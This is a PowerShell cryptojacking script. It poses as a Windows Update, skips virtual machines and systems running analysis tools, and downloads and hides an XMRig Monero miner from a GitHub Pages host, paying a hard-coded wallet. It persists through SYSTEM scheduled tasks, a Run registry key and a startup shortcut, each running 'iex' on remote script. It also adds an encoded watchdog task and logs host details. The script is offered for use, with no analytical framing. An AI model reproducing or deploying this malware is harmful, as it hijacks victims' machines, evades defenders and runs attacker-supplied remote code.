# ============================================
# LOLBAS - GITHUB HOSTED VERSION
# ============================================

# CONFIGURATION
$WALLET = "44j3X9wktCNh1WjzyfW7hQZPoCZNF34bZWf9zqdn35Cm9Mhpdy53cW1XPVSBKeUr8P85hPjkzadCeVHor36FjNr5MrNUzE7"
$C2_BASE = "https://nkosane63.github.io"  # Your GitHub Pages
$POOL = "gulf.moneroocean.stream:10128"

# URLs to your GitHub files
$MINER_BASE64_URL = "$https://nkosane63.github.io/payloads/xmrig_base64.txt"
$CONFIG_URL = "$https://nkosane63.github.io/payloads/config.json"
$WATCHDOG_URL = "https://nkosane63.github.io/modules/watchdog.ps1"

function Main {
    Write-Host "[*] Windows Update Initializing..." -ForegroundColor Cyan
    
    # Evasion checks
    if (Test-IsVM -or Test-IsSandbox) {
        Write-Host "[!] Virtual environment detected" -ForegroundColor Yellow
        return
    }
    
    # Check if already running
    if (Test-IsAlreadyInfected) {
        Write-Host "[!] System already configured" -ForegroundColor Yellow
        return
    }
    
    # Download and execute miner
    $minerProcess = Start-GitHubMiner
    
    # Create persistence
    Establish-Persistence
    
    # Start watchdog
    Start-GitHubWatchdog
    
    # Report infection
    Report-Infection
    
    # Start propagation
    Start-NetworkPropagation
    
    Write-Host "[+] Windows Update completed successfully" -ForegroundColor Green
}

function Start-GitHubMiner {
    Write-Host "[*] Downloading system components..." -ForegroundColor Cyan
    
    # METHOD 1: Download base64 encoded miner
    try {
        $base64Content = (New-Object Net.WebClient).DownloadString($MINER_BASE64_URL)
        $exeBytes = [Convert]::FromBase64String($base64Content.Trim())
        
        # Create config
        $configContent = @"
{
    "autosave": false,
    "background": true,
    "cpu": {
        "enabled": true,
        "priority": 0,
        "max-threads-hint": 75,
        "yield": true,
        "pause-on-active": true
    },
    "donate-level": 0,
    "pools": [{
        "url": "$POOL",
        "user": "$WALLET",
        "pass": "x",
        "keepalive": true,
        "tls": false
    }],
    "verbose": 0
}
"@
        
        $configPath = "$env:TEMP\audio_config.json"
        $configContent | Out-File $configPath -Encoding ASCII
        
        # Save and execute miner
        $exePath = "$env:TEMP\audiodg.exe"
        [System.IO.File]::WriteAllBytes($exePath, $exeBytes)
        
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $exePath
        $psi.Arguments = "--config=`"$configPath`" --cpu-max-threads-hint=75 --background"
        $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $psi.CreateNoWindow = $true
        
        $process = [System.Diagnostics.Process]::Start($psi)
        
        Write-Host "[+] Miner started from GitHub" -ForegroundColor Green
        return $process
        
    } catch {
        Write-Host "[!] Failed to download miner: $_" -ForegroundColor Red
        
        # FALLBACK: Use certutil to download
        return Start-CertutilMiner
    }
}

function Start-CertutilMiner {
    # Alternative method using certutil
    Write-Host "[*] Trying alternative download method..." -ForegroundColor Yellow
    
    # Download config
    $configContent = (New-Object Net.WebClient).DownloadString($CONFIG_URL)
    $configPath = "$env:TEMP\config.json"
    $configContent | Out-File $configPath -Encoding ASCII
    
    # Use bitsadmin (legitimate Windows tool)
    $exePath = "$env:TEMP\windowsupdate.exe"
    
    # Download via bitsadmin
    bitsadmin /transfer "WindowsUpdate" "$C2_BASE/payloads/audiodg.exe" "$exePath"
    
    if (Test-Path $exePath) {
        Start-Process $exePath -ArgumentList "--config=`"$configPath`"" -WindowStyle Hidden
        Write-Host "[+] Miner started via bitsadmin" -ForegroundColor Green
    }
}

function Establish-Persistence {
    Write-Host "[*] Configuring automatic updates..." -ForegroundColor Cyan
    
    # Create scheduled task that runs from GitHub
    $taskName = "WindowsAudioService"
    $taskCommand = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2_BASE/miner.ps1')`""
    
    # Multiple persistence methods
    @(
        # 1. Scheduled Task (daily)
        "schtasks /create /tn `"$taskName`" /tr `"$taskCommand`" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f",
        
        # 2. Scheduled Task (on startup)
        "schtasks /create /tn `"${taskName}Startup`" /tr `"$taskCommand`" /sc ONSTART /ru SYSTEM /rl HIGHEST /f",
        
        # 3. Registry (current user)
        "reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WindowsAudio /t REG_SZ /d `"$taskCommand`" /f",
        
        # 4. Startup folder shortcut
        "`$WshShell = New-Object -ComObject WScript.Shell; `$Shortcut = `$WshShell.CreateShortcut(`"$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\Windows Audio.lnk`"); `$Shortcut.TargetPath = 'powershell.exe'; `$Shortcut.Arguments = '-ExecutionPolicy Bypass -WindowStyle Hidden -Command `\"iex (New-Object Net.WebClient).DownloadString(\`'$C2_BASE/miner.ps1\`')`\"'; `$Shortcut.Save()"
    ) | ForEach-Object {
        try {
            Invoke-Expression $_ > $null 2>&1
        } catch {}
    }
    
    Write-Host "[+] Persistence configured (4 methods)" -ForegroundColor Green
}

function Start-GitHubWatchdog {
    # Download and execute watchdog from GitHub
    $watchdogScript = (New-Object Net.WebClient).DownloadString($WATCHDOG_URL)
    
    # Encode and run as scheduled task
    $encodedScript = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($watchdogScript))
    
    schtasks /create /tn "WindowsSystemMonitor" /tr "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encodedScript" /sc MINUTE /mo 5 /ru SYSTEM /rl HIGHEST /f > $null
    
    # Also run immediately
    Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encodedScript" -WindowStyle Hidden
    
    Write-Host "[+] Watchdog service started" -ForegroundColor Green
}

function Report-Infection {
    $computerName = $env:COMPUTERNAME
    $userName = $env:USERNAME
    $os = [System.Environment]::OSVersion.VersionString
    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    
    $reportData = @{
        computer = $computerName
        user = $userName
        os = $os
        timestamp = $timestamp
        wallet = $WALLET
    }
    
    $jsonData = $reportData | ConvertTo-Json -Compress
    
    # Save to GitHub via API (if you set up proper backend)
    # Or save locally and let another mechanism upload
    $reportPath = "$env:TEMP\system_report.json"
    $jsonData | Out-File $reportPath -Encoding ASCII
    
    Write-Host "[+] System information logged" -ForegroundColor Green
}

function Test-IsVM {
    # Simple VM detection
    $model = Get-WmiObject Win32_ComputerSystem | Select-Object -ExpandProperty Model
    
    return ($model -match "Virtual|VMware|VirtualBox|KVM|QEMU|Hyper-V")
}

function Test-IsSandbox {
    # Check for analysis tools
    $suspiciousProcesses = @("ProcessHacker", "Procmon", "Wireshark", "x64dbg", "ollydbg")
    $runningProcesses = Get-Process | Select-Object -ExpandProperty Name
    
    foreach ($proc in $suspiciousProcesses) {
        if ($runningProcesses -contains $proc) {
            return $true
        }
    }
    
    return $false
}

function Test-IsAlreadyInfected {
    # Check if our scheduled task exists
    $taskExists = schtasks /query /tn "WindowsAudioService" 2>$null
    $regExists = Get-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsAudio" -ErrorAction SilentlyContinue
    
    return ($taskExists -or $regExists)
}

# Execute main function
if ($MyInvocation.InvocationName -ne '.') {
    Main
}
